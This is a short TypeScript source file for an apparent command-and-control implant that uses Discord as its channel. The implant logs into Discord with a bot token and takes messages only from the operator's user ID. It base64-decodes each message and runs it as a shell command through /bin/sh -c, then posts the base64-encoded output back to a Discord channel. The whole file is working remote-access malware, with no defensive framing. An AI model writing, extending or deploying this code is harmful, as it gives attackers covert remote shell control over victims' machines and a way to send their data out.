import startGateway from "./discord/handlers/gateway/index.ts";
import conf from "./config.ts"
import { trimPrefix, trimSuffix } from "./utils/strings.ts";
import sendMessage from "./discord/handlers/message_send/index.ts";
import { exec } from 'child_process';

startGateway({
  token: conf.implantToken,
  intents: (1 << 0) | (1 << 9) | (1 << 12) | (1 << 15),
  onOp2: () => {
    console.log("[?] Connected to Discord");
    console.log("[?] Authenticating");
    
  },
  onMessageCreate: async (msg) => {
    if (!(msg.author.id == conf.opId)) return;
    if (!msg.content) return;
    
    const payloadRaw = Buffer.from(msg.content, 'base64').toString('utf8');
    const payload = trimSuffix(trimPrefix(payloadRaw.trim(), "c2-over-discord:server:\n```\n"), "\n```").trim();
    
    console.log(`[?] Recv data from ${msg.author.id == conf.opId ? "Server" : msg.author.username}: ${payload}`);
    console.log(`[?] Cmd: ${payload}`);
    exec(`/bin/sh -c "${payload}"`, (error, stdout, stderr) => {
      if (error) {
        return;
      }
      
      const raw = `c2-over-discord:client:\n\`\`\`\n.\n\n${stdout}\n\n${stderr}\n\`\`\``
      sendMessage({
        channelId: conf.baseChan,
        token: conf.implantToken,
        content: Buffer.from(raw).toString('base64')
      })
    });
    
  }
  
})
